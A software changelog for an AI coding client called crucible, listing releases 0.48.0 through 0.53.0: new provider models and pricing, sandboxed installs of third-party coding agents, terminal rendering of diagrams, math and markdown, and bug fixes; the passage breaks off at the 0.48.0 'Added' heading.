# Changelog

Notable changes to crucible. Format follows
[Keep a Changelog](https://keepachangelog.com/en/1.1.0/); versioning follows
[Semantic Versioning](https://semver.org/spec/v2.0.0.html). While the version
is 0.x, configuration files, session files and the command-line surface may
change in any release with no deprecation period.

## [Unreleased]

## [0.53.0] - 2026-12-07

**Crucible 0.53.0 offers the newest models and lets you try a coding agent you installed yourself.** Claude Fable 5.2, Gemini 4 Hydrogen, Neon and Carbon, GPT-6.2 Astra and Sol, Muse Ember 1.0, MiniMax-M4, Qwen4-Max and GLM-5.4 join `/model`; Gemini 4 Hydrogen and GLM-5.4 become the Google and Z.ai defaults, and Gemini 4 Argon and 3.7 Flash are gone. `/login` offers *Try your own* where an agent's program is already on your `PATH`, OpenAI's 12-hour prompt cache is asked for and priced, and a plain `cargo build` builds the sandbox helper again. Crucible 0.48.0 to 0.52.0 refuse a configuration holding an `antigravity` agent with no `profileDir`, so give it one before going back to one of them.

### Added

- **Claude Fable 5.2 on Anthropic.** It costs less than Fable 5.1, is priced in `/usage`, and has a fast form at $16 / $80 per million input / output tokens.
- **Gemini 4 Hydrogen, Neon and Carbon on Google.** Gemini 4 Hydrogen is the new Google default; Neon and Hydrogen also take `xhigh`.
- **GLM-5.4 on Z.ai, now the Z.ai default.** It costs what GLM-5.3 does and also reads pictures, video and files.
- **GPT-6.2 Astra and GPT-6.2 Sol on OpenAI.** Both are offered on an API key and on ChatGPT sign-in; the default stays `gpt-6.1-sol`.
- **MiniMax-M4 on MiniMax.** MiniMax's newest model, at every effort level; the default stays `MiniMax-M3`.
- **Muse Ember 1.0 on Meta.** Meta's smallest and cheapest Muse, answering in up to 524,288 tokens; the default stays `muse-spark-1.3`.
- **Qwen4-Max on Qwen.** Offered at `low`, `high` and `xhigh`, the levels Qwen serves for it; the default stays `qwen3.7-plus`.
- **OpenAI's 12-hour prompt cache is asked for, priced and shown.** With `requestedRetention` set to `extended` and `maxSeconds` of 43,200 or more, GPT-5.6 and later on the public API keep their cache for 12 hours, charged at its own 2.5x write rate. `/usage` and `/cache` show that part of the cache write as `kept longer`, counted inside the cache-write total.
- **Your own copy of a registry agent Crucible cannot install is found.** An agent the ACP Registry lists without a checksum, in an archive Crucible does not unpack, or only through `npx` or `uvx` is listed in `/login` and by `crucible agents search` when its command is on your `PATH`, and is offered only as *Try your own*. Crucible never installs it or runs `npx` or `uvx`.
- **Try a coding agent you installed yourself.** Where a catalog or registry agent's program is on your `PATH`, `/login` offers *Try your own* ahead of *Install*, showing its path, arguments, environment and what it can read; `crucible agents try <agent>` does the same without a conversation. A try finds the program as a launch would and writes its instance without starting it, and the agent then runs under the conversation's sandbox setting like any other, following a link on `PATH` to the file it leads to.

### Changed

- **DeepSeek's models are listed by their versions.** `/model` lists `deepseek-flash` as `deepseek-v4.1-flash-1017` and `deepseek-v4-pro` as `deepseek-v4-pro-0813`. `--model`, the configuration and what is sent to DeepSeek still use the short names.
- **Agent installs follow your sandbox setting.** Installing or updating an agent from the ACP Registry probes its program in the sandbox only when the sandbox setting is on, and as a plain local process when it is off, as it is by default; the install question says which.

### Fixed

- **Antigravity's own `agy` works with no install.** Crucible finds Antigravity as `agy` or `antigravity` on your `PATH`, or under the name set in `executable`, and `/login` asks which to run when a release Crucible installed exists too. Crucible 0.48.0 to 0.52.0 refuse a whole configuration holding an `antigravity` agent with no `profileDir`, so remove that entry or give it one before going back to one of them.
- **A plain `cargo build` builds the sandbox helper too.** Building from source left out `crucible-sandbox-broker`, so a sandboxed session refused to start; both programs are now built side by side, as a release ships them.
- **`gpt-6.1-sol`, `gpt-6-sol` and `gpt-6-luna` are priced.** On an OpenAI API key `/usage` shows their cost instead of `not priced`, including the doubled input and cache rates over 272K input tokens.
- **Faster Windows privacy hardening and picture cache writes.** Skips redundant recursive NTFS DACL propagation on already-narrowed directories and batches queued picture-cache pruning, eliminating quadratic slowdowns on large directories.

### Removed

- **Gemini 4 Argon and Gemini 3.7 Flash are gone from `/model`.** Google deprecated both and sends them on to Gemini 4 Carbon and Gemini 3.8 Flash; pick one of those instead.

### Security

- **`serde_json` 1.0.157 fixes RUSTSEC-2026-0649.** Crucible never deserializes a `RawValue`, but no longer ships the version the advisory names.

## [0.52.0] - 2026-11-27

**Crucible 0.52.0 draws diagrams, display math and images as pictures in the terminals that can show them.** Mermaid diagrams become pictures in Kitty, and in WezTerm or iTerm2 in the full screen; display math does too on Linux with TeX Live; images a turn names are shown under its answer; and a resumed session gets its diagrams back from an owner-only cache. Sequence diagrams, gantts and git graphs are now drawn as text, and code on a light terminal is readable again. A script client must move to client protocol revision 7, which adds `show_image`.

### Added

- **Diagrams are drawn as pictures in Kitty.** A Mermaid diagram in an answer is shown as a picture in the theme's colours, in both screen modes, and scrolls with the transcript; inside tmux passing through to Kitty, set `output.images = kitty` and use the native screen. Up to 16 pictures or 1.5 MiB are kept, and the oldest goes back to text first. Set `output.diagrams = text` or `output.images = off` to keep diagrams as text.
- **Images a turn names are drawn.** In a terminal that draws pictures, an image the answer names by a workspace path, or a picture a tool read, is shown under the answer once the turn ends, up to eight per turn. It is read only where `read` may read it, and nothing is ever fetched from the network.
- **A resumed session shows its diagrams as pictures.** Diagrams drawn as pictures are kept in an owner-only cache in `~/.crucible/pictures/`, at most 32 MiB and 14 days, so `--continue`, `--resume` and `/resume` show them again without drawing them afresh. A resumed session also shows again the images its turns named.
- **Diagrams now draw as pictures in WezTerm and iTerm2.** In the full screen, a Mermaid diagram is shown as an image through iTerm2's protocol where the terminal support table draws it, and it is written only while the whole picture is in view. Sixel and native-mode iTerm2 pictures stay as text until those terminals have been verified.
- **Resize a picture by clicking it.** In fullscreen, a click on a diagram drawn as a picture, or Ctrl+O Enter, cycles it through Fit, Large and Full. A click on a drawn block's label opens its source. Native mode keeps each picture at the size it is first shown at: Fit for a diagram, Large for a formula.
- **Display math is drawn as a picture.** On Linux with TeX Live (`latex` and `dvisvgm`) and the sandbox's Linux backend, a display formula is made into a picture by TeX, run in the sandbox off the drawing thread, and replaces its text in Kitty, and in WezTerm or iTerm2 in the full screen; everywhere else it stays text. `/settings` says beside the Math row whether math pictures were found, and why not.

### Changed

- **A client with no terminal can show an image a turn named.** Client protocol revision 7 adds the `show_image` command, which names an image by the path the turn wrote and returns it as a PNG or says why it is not shown; the file is read only where a tool reading it could. A client must now send revision 7, since a build speaks only its own revision.
- **Mermaid sequence diagrams, gantts and git graphs are drawn as text.** They are drawn whole with box characters, within per-kind size caps, or shown exactly as written with the reason, as flowcharts, state and ER diagrams already are. A diagram too wide for the terminal, or using a statement that is not drawn (a note, a milestone, a cherry-pick), is shown as written.

### Fixed

- **Code on a light terminal is readable again.** With a light theme, or a light background your terminal reports, and no `syntaxTheme` set, fenced code was drawn in Monokai Extended, whose strings stand at 1.4:1 on white. It is now drawn in Coldark-Cold, whose colours all stand at 6:1 or better. A dark background keeps Monokai Extended, and a `syntaxTheme` you set is kept.
- **Nested, quoted and listed code blocks stay inside their frames.** A block opened with four backticks is no longer closed by an inner line of three, and a block inside a quote or list item now closes on its own fence without the quote marker or the item's indent on its rows. A backtick fence whose info string holds a backtick reads as prose, and inline code opened by two backticks closes only on two, so ``a `tick` inside`` shows its inner backticks.
- **Diagrams the layout engine would draw wrong are shown as written.** An entity-relationship diagram whose lines would cross its boxes, and a flowchart or state diagram whose labels would sit on the wrong line, are now shown as their Mermaid source with the reason (`tangled relationships` or `misplaced labels`), never drawn wrong. Diagrams the engine lays out correctly draw as before.

## [0.51.0] - 2026-11-16

**Crucible 0.51.0 draws what the model writes, and lets its questions wait while it works: tables at every width, alerts, links, footnotes, diffs, math and Mermaid flowcharts, state and ER diagrams are laid out as text, and a question the model asks without stopping its turn waits in a dock above the prompt.** Client protocol revision 6 lets a client with no terminal answer those questions and refuses a revision 5 frame, and after compaction or a resume the model is shown your request again word for word. Under the new `output.images` setting's `auto`, a terminal known to draw pictures is asked what it draws before the first key is read, and one that never answers can add about 2 seconds to start; `off` skips the question.

### Added

- **Questions the model leaves waiting are answered in a dock above the composer.** When the model asks without stopping its turn, a row above the prompt says how many questions wait; `/questions` or `Tab` opens it to answer, review and submit while the turn keeps running, and the prompt stays usable beside it. A refused submission keeps what you wrote, and a question that must be answered now still stops the turn as before.
- **A drawn table, formula, diagram or diff gives back the markdown it was drawn from.** In the full screen, a drag over any row of one copies its whole source, and in both screen modes Ctrl+O lists every drawn block's source after any cut results.
- **Mermaid flowcharts, state diagrams and ER diagrams are drawn as text.** A diagram within its size caps is drawn whole with box characters, or shown exactly as written with the reason; class diagrams and flowcharts with groups are shown as written. The new `output.diagrams` setting (`written`, `text` or `image`, in `/settings`) chooses how diagrams are shown, and the status row of a Mermaid block names its kind.
- **crucible learns which terminals can draw pictures.** A new `output.images` setting (`auto` by default, or `kitty`, `iterm2`, `sixel`, `off`) picks the protocol a session would draw pictures with, and the `/settings` Images row says when a protocol is not available where the session runs; pictures are still shown as text in this release. Under `auto`, on a terminal known to draw pictures, crucible asks before it reads a key, and a terminal that never answers can add up to about 2 seconds to start; set `output.images` to `off` or to the protocol the terminal draws to skip the question.
- **Linux sandboxes can hold a run to a disk total.** A run with no writable host path can now ask for `disk_limit`: everything it writes to its root, `/tmp` and home stops at one total, rounded down to whole pages, and setting an extended attribute fails under the ceiling. It needs a Bubblewrap that lists `--size`; a run that can write to the host is still refused one.

### Changed

- **A client with no terminal can answer the model's questions after its call returned.** Client protocol revision 6 adds the `answer` command, which names a waiting batch by the session it was asked in and starts the turn that delivers it, and the `waiting` progress report, which lists what still waits; both need the `questions` capability. A frame that says revision 5 is refused as an unsupported version, and the terminal still answers questions as they are asked.
- **Tables and rules are drawn again at every window width, and a block still arriving shows one status row.** A table or rule narrowed or widened after it arrived is laid out for the new width instead of breaking into fragments. While a table, display formula, Mermaid diagram or diff streams, the transcript shows one row such as `◇ drawing a table · 4 lines so far` in its place and draws the block whole once it closes.
- **A wrapped list item continues under its words, and a wrapped quote keeps its bar on every row.** A bullet, task or numbered item longer than the window no longer runs back to the left edge under its mark, and a numbered item hangs after its own number. This holds in both screen modes and both glyph sets, and is laid out again when the window changes width.
- **A code block is drawn in a frame that names its language, and a long code line copies as written.** The top edge shows the language the fence named, every line stands behind a bar, and a line too long for the window is cut at the edge and its later rows are marked `┆`. In the full screen, crucible's own selection copies the code without the frame and a wrapped line as the one line it was.
- **A pipe table written without its outer bars is drawn as a table.** A line such as `name | since` over a matching delimiter row such as `--|--` is now laid out like any other table, in both screen modes. It streams as prose until the delimiter row arrives, then is redrawn as the table.
- **Alerts show their kind.** A quote that opens with `[!NOTE]`, `[!TIP]`, `[!IMPORTANT]`, `[!WARNING]` or `[!CAUTION]` is now drawn with a quiet bar down every row and the kind's mark and word in bold in place of the marker, in both screen modes and in ASCII. Any other kind, or a marker with text after it on its line, stays an ordinary quote shown as written.
- **Reference links, angle-bracket addresses and `www.` addresses read as links.** A reference to a label an earlier line defined, as in `[the docs][docs]`, is drawn as its words linking to that address, and the definition line is drawn as the address. `<https://…>` and `<name@host>` drop their brackets, and a word beginning `www.` links to its `https://` address; brackets with no earlier definition, such as `[TODO]`, stay as written.
- **Pull request, issue and commit addresses are drawn as their references, and a link's words are followed by where it goes.** A GitHub or GitLab address of a pull request, merge request, issue or commit is drawn as `#1324`, `!12` or a seven-digit hash in the repository you are in, and as `owner/repo#1324` elsewhere, still a link to the whole address. A link whose words are not its address is followed by its address in quiet grey, kept to its host and first segment with `/…` (`/...` in ASCII) where more follows and at most 24 columns before the ellipsis, and an image reads `[image: alt] (path)` with nothing fetched. Ctrl+O lists the whole of every address drawn shorter, those in table cells included, and output with no colour or to a file keeps links as written.
- **Diffs in a reply are drawn as changes, and Ctrl+O shows every line of a folded one.** A `diff` or `patch` fence in an answer is now drawn in the box a tool's edit gets, with line numbers, the words that changed and one header per file; a fence that is not a unified diff, names more than 8 files, runs to 2048 lines or more or passes 16 KiB is shown as the model wrote it. A file of more than 32 rows folds around a row that names Ctrl+O, which now shows a tool's folded change under its call with every line, and output to a file or a pipe keeps the count and names no key.
- **Math in an answer is drawn as text.** Inline `$…$` and `\(…\)` and display `$$…$$`, `\[…\]` and math fences are no longer read as markdown, so no asterisk or backslash inside a formula is lost; a formula that cannot be drawn cleanly is shown exactly as written. The new `output.math` setting (`written`, `text` or `image`, in `/settings`) chooses how math is shown, and under `output.glyphs = ascii` its structure is drawn in ASCII.
- **Headings underlined with `=` or `-` are drawn as headings, and the first three levels read apart.** A line over a row of `=` or `-` now draws as a heading with no underline, as `#` headings already did. A first-level heading wears a heavy rule under its words and a second-level one a light rule, each as wide as the words; the third level and below have none.
- **Code indented four spaces is drawn as code.** A block a reply indents four spaces after a blank line now sits in the same frame as a fenced block, without its indent and without prose styling, and a `---` under it no longer turns it into a heading. Indented lines inside a list item, in a quote, or straight under a paragraph line still read as text.
- **Footnotes and a few HTML tags in an answer are now drawn, not shown as markup.** A footnote reference is a superscript number and its note a quiet numbered line, and under `glyphs: ascii` the reference is a bracketed number. `<kbd>`, `<sub>`, `<sup>`, `<br>`, `<details>` and `<summary>` are read: keys in the colour of code, sub and superscripts as Unicode characters, and a details block drawn open behind its summary. Any other tag is still shown as written.
- **A backslash at the end of a line breaks it, and entities draw what they name.** In a paragraph, a list item or a quote, a `\` before a line break that more of the paragraph follows is no longer drawn; before a blank line or a line that opens a block it stays as written. Outside code, `&amp;`, `&lt;`, `&copy;`, other common names and numeric references such as `&#169;` appear as the characters they name, and a reference to an escape or another character a screen would not draw as itself is shown as written.
- **Single tildes now strike a phrase, and weight with emphasis shows as both.** A phrase between two single tildes, such as `~one~` or the `3 seconds, then 5` in `2~3 seconds, then 5~10`, is struck through under GitHub's rules, while paths like `~/Projects` and approximations like `~5` stay as written. While the closing tilde may still arrive, what follows the opener is shown in the live foot and joins the transcript once decided, for at most 4 KiB within its paragraph. `***both***` and an italic run inside bold are now drawn bold and italic together.
- **A file edit is drawn as a change box.** A tool's edit now opens with the file's path and `+N −M`, shows its rows on tinted grounds with changed words raised and unchanged code in the file's colours, and folds anything past 32 rows to its first 24 and last 4. Sessions saved before this release still open and draw the box without the file's name.
- **A file change opens on a summary in words, and its coloured bands are whole.** The box around an edit now opens `╭─ path · Added N lines, removed M lines`, with the counts in bold in the added and removed colours and a side with no lines left out. Each changed line's ground runs unbroken from its number to one column short of the transcript's right edge whatever the line's length, and a line too long for it ends in `…` on that ground.
- **The memory budget for a session with colour on is now 45 MB, up from 35 MB.** Reading code in colour compiles each language's patterns and keeps them, about 5 MB for a language that no way of loading the syntax definitions removes, and drawing math and diagrams keeps about 2 MB more; the budget with colour off stays at 35 MB. Syntax themes are no longer kept: only the theme in use is decoded, which saves about 0.7 MB in a colour session and about 3 ms at its start.
- **The model keeps your request in view after compaction and resume.** What you asked for, and every later instruction, steer or answer, is restated word for word whenever compaction or a resumed session has removed it from what the model sees. Long requests and long histories of instructions are kept to a stated bound, and the model is told when part is not shown.

## [0.50.0] - 2026-11-06

**Crucible 0.50.0 adds Mistral as a provider and brings the model lists up to date: Gemini 4 Argon, gpt-6.1-terra, Kimi K3.1 Pro, MiniMax-M3.1-Flash and Muse Wonder are offered, and `deepseek-flash` is now DeepSeek-V4.1-Flash-1017, the name `/model` shows beside it.** Mistral Large 4 is a Preview model whose terms let Mistral train on what you send, so crucible asks before the first request. `MiniMax-M2.7`, which MiniMax retires on 18 November, is gone from `/model`.

### Added

- **Gemini 4 Argon.** Google's top tier, `gemini-4-argon`, is now in `/model` with low, medium and high thinking, implicit caching and Priority speed. It needs a paid Google key, and its price doubles on 1 December 2026.
- **gpt-6.1-terra.** OpenAI's `gpt-6.1-terra` is offered at every effort rung, with fast mode and its cache and over-272K prices recorded. A ChatGPT sign-in can use it too.
- **Kimi K3.1 Pro** and K3.1 Pro Highspeed are offered under MoonshotAI. K3.1 Pro always reasons, with `max` as Kimi's own default, and the highspeed form is a fast model of its own at about 2x the quota for 2–3x the speed.
- **MiniMax-M3.1-Flash.** MiniMax's new model is offered at every effort rung, and `MiniMax-M2.7`, which MiniMax retires on 18 November, is gone from the model list. `MiniMax-M3` stays the default, and its output limit is now 524,288.
- **Mistral.** Mistral Large 4 is available under `MISTRAL_API_KEY`, with low, medium and high effort. It is a Preview model, and Mistral's terms let it train on what you send and what it answers with no opt-out, so crucible asks before the first request, as it does for its versioned name and the two `labs` models.
- **Muse Wonder.** `muse-wonder-1.0` is offered with every reasoning rung, and `muse-spark-1.3` now serves `max`, which Meta's reasoning page supports there and not on the contributor variant. `muse-wonder-full-1.0` stays unoffered: Meta serves it only inside Muse Code subscriptions.

### Changed

- **DeepSeek V4.1 Flash.** `deepseek-flash` is now DeepSeek-V4.1-Flash-1017, and `/model` shows it by that name, as it shows `deepseek-v4-pro` as DeepSeek-V4-Pro-0813. Both DeepSeek models start at their native 1,048,576-token window instead of 1,000,000. `deepseek-v4-flash` and `deepseek-v4-flash-vision-exp` are still accepted by DeepSeek and answer as `deepseek-flash`.

### Fixed

- **A control character in an update notice no longer pushes its row past the window.** The notice now counts it as the space it draws.
- **A narrow status row keeps the permission mode whole.** Below 24 columns the mode stays readable and the window reading shortens to `N%` or goes to make room. A row too narrow for the mode shows only the reading instead of the mode's first letters.
- **The first sandboxed command on Windows no longer waits for a profile.** Windows sandbox setup now builds the sandbox account's profile, which took over 20 seconds during the first command on a CI runner. Setup takes that much longer instead, and an account set up by an earlier version still waits once unless setup is run again.

### Internal

- **The model-drift check now reports models of families crucible does not offer, and a vendor reusing a model name.** A family's model is listed as a lead whatever its release date, and a revision such as DeepSeek's V4.1-Flash-1017 is no longer silent. A family is still chosen by hand.

## [0.49.0] - 2026-11-04

**Crucible 0.49.0 can browse, install, launch, update and sign in to the ACP Registry's binary agents from `/catalog`, `/login` or `crucible agents`.** A sign-in that needs a real terminal now suspends Crucible and runs the vendor's command outside the sandbox after a per-run yes. The registry is not reviewed, so a generic content-use warning and the conversation's network policy hold it, and its reach is unrecorded.

### Added

- **ACP Registry agents can be browsed, installed, launched and kept current from `/catalog`.** After your yes Crucible downloads the registry's archive within its cap, surveys it, and runs the vendor's program once in the closed sandbox to probe it. The registry is not reviewed, so the generic warning and the conversation's network policy are what hold it.
- **`/catalog` lists the coding agents the ACP Registry offers.** Search by name or licence, open one to see its versions, licence, terms, caution and receipts, and add it after one yes; the line after names the instance written to your configuration.
- **npm agents whose install script was built at review now install.** crucible fetches the build from the catalog's own host, holds it to its hash and size, and replaces the package's directory with it. Nothing from it runs at install, so it works on every platform with no sandbox, and `crucible agents verify` covers its files.
- **Catalog agents are configured by key.** An `externalAgents` entry with `driver: "catalog"` names the reviewed agent it runs by `agent`, a key of lowercase letters, digits and hyphens that is never a driver's word, `native` or a Windows device name. A session such an agent ran is bound to that key, so pointing the entry at another agent does not resume it.
- **A catalog agent can keep its own sign-in.** `profileDir` now reaches a catalog agent through the variable its entry names, and is refused, naming the entry, where the entry names none. Under the sandbox, an agent without a `profileDir` may write the hidden places under your home where its entry says it keeps its sign-in, never ones that run as you, hold what signs in as you, or lead out of your home; one with a `profileDir` is given only that directory. An agent whose entry names neither says in the agents listing that it keeps no sign-in under the sandbox.
- **`crucible agents sign-in` can run an agent's own sign-in command.** When an agent's sign-in is a command that reads and writes lines, it now runs through the sign-in door in its sandbox, reaching only the hosts its catalog entry signs in at, and you answer its prompts at your terminal. Each line it prints is marked as the command's.
- **crucible asks GitHub for its reviewed agent catalog once a day.** Beside the release check and under the same `updates.check` setting, crucible fetches a small signed index from the catalog's GitHub release, at most once a day whether or not the attempt succeeds. The index is believed only if it verifies under a key built into crucible, and none is built in yet. `updates.check = "never"` stops it.
- **Antigravity can sign in with Gemini Enterprise.** An `antigravity` entry's `cloudProject` and `cloudLocation` name the Google Cloud project and location a business sign-in is billed to, and crucible writes them into the agent's own settings at that sign-in. Its sandbox now also reaches the Gemini API, Agent Platform and Gemini Enterprise hosts, plus the configured location's own host.
- **Reviewed install scripts now run at install on Linux.** A catalog release whose review marks an install script to run at install can now be installed from `/agents` in a conversation on Linux, and is always asked about, even under `agents.update = "reviewed"`: the script runs in a sandbox of its own and must leave its package exactly as the review listed it. Such a release is refused before anything is fetched with the sandbox off, on macOS, Windows or FreeBSD, with more than sixteen such scripts, or from `crucible agents install`.
- **`/login` installs, updates, rolls back and signs in an agent itself.** Choosing *Install*, *Update*, *Roll back* or a sign-in method on `/login`'s agent screen now carries it out there, asking first, showing a download's progress with Escape to cancel it while it runs, and returning to the agent screen with the row's new state. A method that takes a key asks for it once, as hidden input, and crucible keeps it for that agent and method.
- **npm agents install through `/catalog`.** A catalog agent that runs on Node now installs after your yes, with every package pinned by SHA-512 and its install scripts listed first.
- **npm agents show their tree's licences and get their programs.** The install question counts the licences of every package, and the agent's `.bin` holds each program its tree declares.
- **Agents the catalog ships as Python packages now install and start.** crucible installs the Python build the catalog pins, together with the agent's wheels and a fixed `launch.py`, and never uses a Python of yours. The install question's `Started as:` line shows the whole start, such as `python/bin/python3 -I launch.py acp`, and crucible refuses to start such an agent in any other way.
- **A sign-in that needs a real terminal now suspends Crucible and runs outside the sandbox after a per-run confirmation.** The child gets the terminal, its own process group and a ten-minute bound, and Ctrl+C reaches only it. Where the sandbox is required or output is redirected, the route is refused.

### Changed

- **`crucible agents` searches, installs, adds, updates, rolls back, removes, verifies and signs in catalog agents from the command line.** An install, add, update, rollback or removal asks on the terminal first and takes only a choice's number as its answer, unless `agents.update = "reviewed"` already allows that update; with no terminal to ask on it changes nothing and ends 1, so a script that ran `crucible agents install antigravity` unattended now installs nothing. `sign-in` takes `--method` or the only method offered, and asks for a key at a hidden prompt. `install` now takes the agent as the catalog names it, with an optional version.
- **A home file that writes one agent profile directory two ways is now refused.** Two `externalAgents` entries that name the same directory differently, such as with and without a trailing `/`, or through a link where both directories exist, would have signed in and out under separate records for one set of credentials, so the file is refused naming both entries and asking for one spelling. Entries spelled alike still share their profile, nothing is rewritten, and a 0.48.2 file that spells each directory once reads as before.

### Fixed

- **A catalog agent's install script, smoke run and sign-in now ask for its own content-use yes.** A released build used to refuse them, because it could not hold a route it had not been compiled with; it now learns the route from the signed entry, and a yes for one agent never covers another. An entry named after Claude Code cannot borrow that agent's yes.
- **`/login` finds a catalog agent's instance added while crucible runs.** It no longer says none is configured until a restart, and a configuration file it cannot read is said.
- **A question asked before a change stands whole in native mode.** The install, add, sign-in and sign-out questions of `/login`, `/logout` and `/agents` now take the whole window where they need it, as on the full screen, so you see the headline, every fact and every choice before you answer. Transcript rows they push off the top stay in your terminal's scrollback.

### Documentation

- **The `/catalog` panel and its docs now say the agents come from the ACP Registry.** They state the generic content-use warning, the unrecorded network reach and the absence of review, revocation and anti-rollback, and `/agents` is reserved for a future mechanism.

## [0.48.2] - 2026-10-23

**Crucible 0.48.2 fixes how installed coding agents stop, sign out and resume,
and draws the first frame sooner on a disk filesystem.**
A run crucible cannot confirm stopped now holds every later launch, connect,
sign-out and resume of that agent until crucible restarts, and says why. A
Claude Code session the agent no longer has starts a new one instead of failing
on every message, and a sign-out or prompt that cannot go ahead is refused
before anything is written or started. A new session's index is now written
just after the welcome screen rather than before it.

### Fixed

- **Account steps wait out a run that may still be running.** If a run of an installed agent could not be confirmed to have stopped, connect, sign-out and `/login`'s status check on that agent are now refused with the same restart-crucible message a new run gets. Before, they started another copy of the agent beside it.
- **Signing out of an agent whose program is missing no longer disables anything.** Where the agent's program could not be found, a sign-out of an already-allowed agent used to turn off every instance on its profile and then report the sign-out as unverified. It now says the agent cannot be started and changes nothing, as it already did for an agent not yet allowed.
- **A Claude Code conversation whose session the agent no longer has starts a new one.** Before, when Claude Code answered a resume with "No conversation found", every later message asked for the same missing session again and failed. Now that message fails once, saying the session is gone, and the next message starts Claude Code on a new session.
- **An agent question that goes unanswered or is declined now says what starting the agent runs.** On an installed agent's route, a run with no terminal and a client that declines are told the same launch sentence the question shows, after the vendor's words. Before, they were told only the vendor's sentence.
- **Startup no longer waits on the session index's disk syncs.** A new session wrote and synced its recent-sessions index before the welcome screen, which on a disk filesystem pushed the first frame past its 20 ms budget. Those writes now happen on the session's writer right after the first frame, in the same order, so a crash leaves the session and its index as recoverable as before.
- **A session an agent said was gone no longer fails again when picked back up.** After a turn failed because the installed agent said it had no session by that name, `--continue` and `/resume` now start the agent on a new session instead of asking for the gone one again. The session log records this with a line guarded as format 15 while its header stays 14, so a rollback to 0.48.1 refuses only a log in which an agent said its session was gone.
- **A disconnect or sign-out that could not be saved no longer claims it stopped a run it did not.** When the settings file cannot be written, the terminal said "Stopped for this run only" even for an agent the conversation was not using. It now says that only when this conversation's run was stopped, and otherwise says only that the disconnect or sign-out failed.
- **A launch that cannot be spoken to no longer starts a second agent beside it.** When an agent started without a pipe and crucible could not confirm that stopping it worked, the refusal now says so and keeps the cause, and the next launch is refused until crucible is restarted. Before, it said the agent was stopped and started another.
- **A changed agent program is refused in words that say what counted.** The refusal names a change to the program's contents or, on Unix, its permissions, owner or links, and says to restart crucible instead of pointing to a *Check again* choice it never offered. The agents page says what is compared on each platform.
- **The agents page names every rule a session allow drops.** It now says which rule is kept for which command, and that a rule is also dropped for whitespace other than a plain space, a byte-order mark, or words with no letter or digit, with the exact wildcard and shell-syntax characters checked.
- **A sign-out whose yes cannot be written now says nothing changed.** When you sign out an installed agent and crucible cannot write down your yes to its route, it now says so, gives the reason, and confirms nothing was changed, as connecting does. Clients receive a new `hold_unkept` logout outcome instead of a bare failure.
- **An agent you start crucible on no longer gets a second process after a stop crucible could not confirm.** A run opened at startup now uses the same run control as every later run of that agent. A later `/resume` onto the agent, or moving back to it, is refused next to a run not confirmed stopped, as it already was for a route opened after startup.
- **A failed turn or close after an unconfirmed stop now says why.** When crucible could not confirm that an installed agent's run had stopped, the failure named only that the run may still be running; it now also gives the error the stop left.
- **A prompt an installed agent could never take is refused before its route is asked about.** On an agent route with no yes, a prompt carrying an attachment, or one to an agent whose program is not found, put the content-use question and wrote your yes before it was refused. It is now refused at once with its reason, and nothing is written or started.

## [0.48.1] - 2026-10-22

**Crucible 0.48.1 starts installed coding agents faster and fixes how they
launch, stop and sign out.**
Starting an agent no longer reads its program first, which took about 670 ms
for a 64 MiB program on a CPU without SHA instructions. A launch cancelled
mid-start, a stop the agent ignored and a session the agent lost no longer keep
the conversation from its next turn, and a route rebuilt for the same agent
starts no second run beside the first. Signing out of an agent now asks before
running it, an agent that is not installed is refused before any question, and
a removal that cannot be saved says the agent was stopped.

### Changed

- **Starting an installed agent no longer reads its program first.** crucible used to digest up to 64 MiB of the agent's program three times per start, about 670 ms on a desktop CPU without SHA instructions. It now compares the program's metadata instead: size, modification time, inode and change time on Unix, where a same-size replacement is still refused, and size and modification time only on Windows.

### Fixed

- **A launch cancelled mid-start no longer wedges its agent.** Dropping an external agent's launch after its process started used to leave every later launch refused as already running. The place is now released, and kept only when the stop of a process crucible could not speak to was abandoned.
- **A gone agent session no longer blocks the conversation.** When Antigravity answers that the session crucible asked it to resume does not exist, that message fails with what the agent said, and the next one starts a new agent session instead of asking for the lost one again.
- **An installed agent's launch question now says everything starting it runs.** The terminal and clients with no terminal both say that starting the agent runs the hooks, helper commands, MCP servers and plugins its profile names, and any the project's own settings name. Before, the terminal left out helper commands and project settings, and other clients were told only the vendor's words.
- **`/model` can leave an agent that chooses its own model.** On the route of an agent such as Antigravity, `/model provider/model` now moves the conversation onto that provider's model, in a new session, as it does from a client with no terminal, instead of saying the agent chooses its own model.
- **The no-models warning now names the installed coding agent.** With nothing set up, it tells you to run `/login` to sign in or to use an installed coding agent, or to set an API key variable, and no longer sends you to `/model` after a login that already took a model. The agent pages no longer say an agent may fail to run in the conversation's mode.
- **A prompt sent after a stop the agent ignored is no longer lost.** When an installed agent did not heed a stop within its grace, the next prompt was refused before it reached the agent and had to be typed again. It now goes to a new run of the agent, resuming its session, and if the old run cannot be confirmed stopped, the prompt is refused and says so.
- **A route rebuilt for the same agent no longer starts a second run beside one still held.** After `/resume`, a move onto an agent or a connect, crucible now refuses to launch a run while an earlier run of that agent entry is live or could not be confirmed stopped.
- **Signing an agent out now asks before it runs the agent.** Signing out of an agent you had not yet agreed to start used to write off its instances and report the sign-out unverified, without asking you anything. Now the question comes first, and saying no changes nothing.
- **A stop abandoned partway now says so.** When an external agent's run is given up on before its stop finishes, the error now says the run "was not stopped to its end" instead of reading like a stop that failed to reap. The error behind a failed stop is now kept with it.
- **A client that did not say it answers account questions can no longer connect an agent by itself.** Such a connect now ends undecided before the agent is started, instead of moving the conversation and writing the route when the agent was already signed in.
- **Connecting to or signing out of an agent that is not installed no longer asks about content use first.** The "cannot be started" message now comes before the question, and nothing is recorded for a launch that cannot happen.
- **A removal that cannot be saved now says the agent was stopped.** When an installed agent's settings cannot be taken out of the configuration file, `/logout` and clients are now told the agent is stopped for this run only and its settings are still saved, instead of only that the removal failed.

### Documentation

- **The agents guide now says which Claude Code session rules are kept.** Allowing a command for the rest of the session keeps the command itself even when it holds `;`, `|` or `$`. Only a rule for the commands that begin with such words is dropped, as before.

## [0.48.0] - 2026-10-21

**Crucible 0.48.0 lets an installed coding agent take a conversation's turns.**
Claude Code and Antigravity's agent server run under the conversation's sandbox
on their own accounts, connected from `/login` and managed from `/logout`, and
`providers.<name>.access` chooses whether each provider is reached by
subscription, key or agent. A `/login` where no provider was being asked now
takes a model, Claude Haiku 5.5 joins `/model`, `/usage` stops pricing a fast
answer at standard rates, and TLS moves to rustls 0.23.46 and refuses the
distrusted emSign intermediates, for six published advisories. Scripts and
clients read new format numbers; before rolling back to 0.47.1, delete each
provider's `access`, and the block listing your installed agents, from your
configuration file.

### Added

